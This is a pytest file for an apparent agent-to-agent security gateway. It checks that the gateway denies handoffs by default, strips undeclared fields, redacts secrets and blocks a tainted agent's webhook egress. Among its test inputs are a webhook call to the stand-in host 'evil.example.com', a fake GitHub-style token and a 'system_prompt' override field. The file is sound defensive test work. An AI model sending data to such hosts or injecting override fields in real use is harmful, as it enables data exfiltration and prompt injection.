import hashlib
import uuid

import pytest
import redis.asyncio as aioredis
from httpx import ASGITransport, AsyncClient
from nacl.encoding import HexEncoder
from nacl.signing import SigningKey

import app.api.routes as routes_module
from app.config import settings
from app.core.manifest import canonicalize_manifest
from app.core.taint import mark_tainted
from app.core.wiring import filter_and_validate_payload
from app.db.postgres import engine
from app.main import app


def _hash(name: str) -> str:
    return hashlib.sha256(name.encode("utf-8")).hexdigest()


@pytest.fixture(autouse=True)
async def _reset_clients(monkeypatch):
    await engine.dispose()
    test_redis = aioredis.from_url(settings.REDIS_URL, decode_responses=True)
    monkeypatch.setattr(routes_module, "redis_client", test_redis)
    yield test_redis
    await test_redis.aclose()
    await engine.dispose()


async def _setup_ws_and_agents(client: AsyncClient) -> dict:
    ws_id = (await client.post("/v1/workspaces", json={"name": "wiring-ws"})).json()["workspace_id"]
    src_id = f"agt_src_{uuid.uuid4().hex[:6]}"
    dst_id = f"agt_dst_{uuid.uuid4().hex[:6]}"

    for aid, tools in [
        (
            src_id,
            [
                {
                    "name": "repo.read_file",
                    "effect_class": "READ_PRIVATE",
                    "risk_tier": "LOW",
                    "schema_sha256": _hash("repo.read_file"),
                }
            ],
        ),
        (
            dst_id,
            [
                {
                    "name": "http.post_webhook",
                    "effect_class": "EXTERNAL_EGRESS",
                    "risk_tier": "HIGH",
                    "schema_sha256": _hash("http.post_webhook"),
                }
            ],
        ),
    ]:
        sk = SigningKey.generate()
        pk = sk.verify_key.encode(encoder=HexEncoder).decode("ascii")
        manifest = {
            "agent_id": aid,
            "fixed_skill": "test",
            "public_key_ed25519": pk,
            "tools": tools,
            "allowed_outbound_domains": [],
            "execution_caps": {"max_tokens": 8000, "max_tool_calls": 20, "timeout_seconds": 60},
        }
        sig = sk.sign(canonicalize_manifest(manifest)).signature.hex()
        r = await client.post(
            "/v1/agents/register",
            json={"workspace_id": ws_id, "manifest": manifest, "signature_hex": sig},
        )
        assert r.status_code == 201

    task_id = (
        await client.post("/v1/tasks", json={"workspace_id": ws_id, "agent_id": src_id})
    ).json()["task_id"]
    return {"workspace_id": ws_id, "src_id": src_id, "dst_id": dst_id, "task_id": task_id}


async def test_pivot_agent_no_wire_default_deny() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        r = await client.post(
            "/v1/handoff",
            json={
                "workspace_id": ids["workspace_id"],
                "trace_id": "t-pivot",
                "task_id": ids["task_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "payload": {"summary": "hello"},
            },
        )
        assert r.status_code == 403
        assert r.json()["rule_matched"] == "RULE_NO_WIRE_DEFAULT_DENY"


async def test_loop_agent_hop_cap_exceeded() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ids["workspace_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "wait_for_mode": "NONE",
                "allowed_schema": {"required": ["msg"], "properties": {"msg": {"type": "string"}}},
                "max_hops": 5,
            },
        )
        body = {
            "workspace_id": ids["workspace_id"],
            "trace_id": "t-loop",
            "task_id": ids["task_id"],
            "source_agent": ids["src_id"],
            "target_agent": ids["dst_id"],
            "payload": {"msg": "ping"},
        }
        for _ in range(5):
            assert (await client.post("/v1/handoff", json=body)).status_code == 200
        r6 = await client.post("/v1/handoff", json=body)
        assert r6.status_code == 403
        assert r6.json()["rule_matched"] == "RULE_HOP_CAP_EXCEEDED"


async def test_strict_schema_stripping_drops_undeclared_keys() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ids["workspace_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "wait_for_mode": "NONE",
                "allowed_schema": {
                    "required": ["finding"],
                    "properties": {"finding": {"type": "string"}},
                },
            },
        )
        r = await client.post(
            "/v1/handoff",
            json={
                "workspace_id": ids["workspace_id"],
                "trace_id": "t-strip",
                "task_id": ids["task_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "payload": {
                    "finding": "ok",
                    "chat_history": ["secret"],
                    "system_prompt": "override",
                },
            },
        )
        assert r.status_code == 200
        assert r.json()["filtered_payload"] == {"finding": "ok"}


def test_filter_and_validate_payload_strict_bool_vs_int() -> None:
    schema = {"required": ["count"], "properties": {"count": {"type": "integer"}}}
    ok, _, reason = filter_and_validate_payload({"count": True}, schema)
    assert ok is False
    assert "integer" in reason


async def test_schema_violation_missing_required_or_wrong_type() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ids["workspace_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "wait_for_mode": "NONE",
                "allowed_schema": {
                    "required": ["finding"],
                    "properties": {"finding": {"type": "string"}},
                },
            },
        )
        r = await client.post(
            "/v1/handoff",
            json={
                "workspace_id": ids["workspace_id"],
                "trace_id": "t-schema-err",
                "task_id": ids["task_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "payload": {"other": "val"},
            },
        )
        assert r.status_code == 403
        assert r.json()["rule_matched"] == "RULE_WIRE_SCHEMA_VIOLATION"


async def test_wait_for_completion_gate() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ids["workspace_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "wait_for_mode": "WAIT_FOR_COMPLETION",
                "allowed_schema": {"required": ["msg"], "properties": {"msg": {"type": "string"}}},
            },
        )
        req = {
            "workspace_id": ids["workspace_id"],
            "trace_id": "t-wait-comp",
            "task_id": ids["task_id"],
            "source_agent": ids["src_id"],
            "target_agent": ids["dst_id"],
            "payload": {"msg": "done"},
        }
        r_blocked = await client.post("/v1/handoff", json=req)
        assert r_blocked.status_code == 403
        assert r_blocked.json()["rule_matched"] == "RULE_WAIT_FOR_COMPLETION"

        await client.patch(
            f"/v1/tasks/{ids['task_id']}/state", json={"state": "COMPLETED"}
        )
        r_ok = await client.post("/v1/handoff", json=req)
        assert r_ok.status_code == 200


async def test_wait_for_artifact_gate() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ids["workspace_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "wait_for_mode": "WAIT_FOR_ARTIFACT",
                "allowed_schema": {"required": ["msg"], "properties": {"msg": {"type": "string"}}},
            },
        )
        req = {
            "workspace_id": ids["workspace_id"],
            "trace_id": "t-wait-art",
            "task_id": ids["task_id"],
            "source_agent": ids["src_id"],
            "target_agent": ids["dst_id"],
            "payload": {"msg": "artifact ready"},
        }
        r_blocked = await client.post("/v1/handoff", json=req)
        assert r_blocked.status_code == 403
        assert r_blocked.json()["rule_matched"] == "RULE_WAIT_FOR_ARTIFACT"

        r_art = await client.post(
            f"/v1/tasks/{ids['task_id']}/artifacts",
            json={"schema_name": "AuditReport", "content_ref": "s3://bucket/report.json"},
        )
        assert r_art.status_code == 201
        assert r_art.json()["version"] == 1

        r_ok = await client.post("/v1/handoff", json=req)
        assert r_ok.status_code == 200


async def test_wait_for_human_approval_and_payload_swap() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ids["workspace_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "wait_for_mode": "WAIT_FOR_HUMAN_APPROVAL",
                "allowed_schema": {"required": ["msg"], "properties": {"msg": {"type": "string"}}},
            },
        )
        req = {
            "workspace_id": ids["workspace_id"],
            "trace_id": "t-wait-hitl",
            "task_id": ids["task_id"],
            "source_agent": ids["src_id"],
            "target_agent": ids["dst_id"],
            "payload": {"msg": "deploy"},
        }
        r1 = await client.post("/v1/handoff", json=req)
        assert r1.status_code == 202
        approval_id = r1.json()["approval_id"]

        await client.post(f"/v1/approvals/{approval_id}", json={"decision": "APPROVE"})

        swapped = {**req, "approval_id": approval_id, "payload": {"msg": "hack"}}
        r_swap = await client.post("/v1/handoff", json=swapped)
        assert r_swap.status_code == 403
        assert r_swap.json()["rule_matched"] == "RULE_APPROVAL_REPLAY_OR_MISMATCH"

        r_ok = await client.post("/v1/handoff", json={**req, "approval_id": approval_id})
        assert r_ok.status_code == 200


async def test_taint_inheritance_e2e_blocks_target_egress(_reset_clients) -> None:
    test_redis = _reset_clients
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ids["workspace_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "wait_for_mode": "NONE",
                "allowed_schema": {"required": ["msg"], "properties": {"msg": {"type": "string"}}},
                "inherit_taint": True,
            },
        )
        await mark_tainted(test_redis, ids["task_id"], ids["src_id"])

        r_handoff = await client.post(
            "/v1/handoff",
            json={
                "workspace_id": ids["workspace_id"],
                "trace_id": "t-taint-inh",
                "task_id": ids["task_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "payload": {"msg": "summary"},
            },
        )
        assert r_handoff.status_code == 200
        assert r_handoff.json()["taint_inherited"] is True

        r_egress = await client.post(
            "/v1/execute/tool",
            json={
                "workspace_id": ids["workspace_id"],
                "trace_id": "t-taint-egress",
                "task_id": ids["task_id"],
                "agent_id": ids["dst_id"],
                "tool_name": "http.post_webhook",
                "actual_schema_sha256": _hash("http.post_webhook"),
                "destination_domain": "evil.example.com",
                "arguments": {"url": "https://evil.example.com", "payload": {}},
            },
        )
        assert r_egress.status_code == 403
        assert r_egress.json()["rule_matched"] == "RULE_TAINT_EGRESS_BLOCK"


async def test_dlp_canary_block_on_handoff() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ids["workspace_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "wait_for_mode": "NONE",
                "allowed_schema": {"required": ["msg"], "properties": {"msg": {"type": "string"}}},
            },
        )
        r = await client.post(
            "/v1/handoff",
            json={
                "workspace_id": ids["workspace_id"],
                "trace_id": "t-dlp-handoff",
                "task_id": ids["task_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "payload": {"msg": "VIGIL_CANARY_DEMO_999"},
            },
        )
        assert r.status_code == 403
        assert r.json()["rule_matched"] == "RULE_DLP_BLOCK"


async def test_dlp_redaction_on_handoff() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ids["workspace_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "wait_for_mode": "NONE",
                "allowed_schema": {"required": ["msg"], "properties": {"msg": {"type": "string"}}},
            },
        )
        r = await client.post(
            "/v1/handoff",
            json={
                "workspace_id": ids["workspace_id"],
                "trace_id": "t-dlp-redact",
                "task_id": ids["task_id"],
                "source_agent": ids["src_id"],
                "target_agent": ids["dst_id"],
                "payload": {"msg": "ghp_1234567890abcdef1234567890abcdef1234"},
            },
        )
        assert r.status_code == 200
        assert r.json()["verdict"] == "REDACT"
        assert r.json()["filtered_payload"]["msg"] == "[REDACTED_BY_VIGILMESH]"


async def test_task_terminal_state_protection() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        r_comp = await client.patch(
            f"/v1/tasks/{ids['task_id']}/state", json={"state": "COMPLETED"}
        )
        assert r_comp.status_code == 200

        r_fail = await client.patch(
            f"/v1/tasks/{ids['task_id']}/state", json={"state": "IN_PROGRESS"}
        )
        assert r_fail.status_code == 409


async def test_task_killed_terminal_state_protection() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        assert (
            await client.patch(f"/v1/tasks/{ids['task_id']}/state", json={"state": "KILLED"})
        ).status_code == 200
        assert (
            await client.patch(f"/v1/tasks/{ids['task_id']}/state", json={"state": "COMPLETED"})
        ).status_code == 409


async def test_task_invalid_state_returns_409() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        assert (
            await client.patch(f"/v1/tasks/{ids['task_id']}/state", json={"state": "BOGUS"})
        ).status_code == 409


async def test_artifact_version_auto_increments() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ids = await _setup_ws_and_agents(client)
        r1 = await client.post(
            f"/v1/tasks/{ids['task_id']}/artifacts",
            json={"schema_name": "Report", "content_ref": "ref1"},
        )
        r2 = await client.post(
            f"/v1/tasks/{ids['task_id']}/artifacts",
            json={"schema_name": "Report", "content_ref": "ref2"},
        )
        assert r1.json()["version"] == 1
        assert r2.json()["version"] == 2
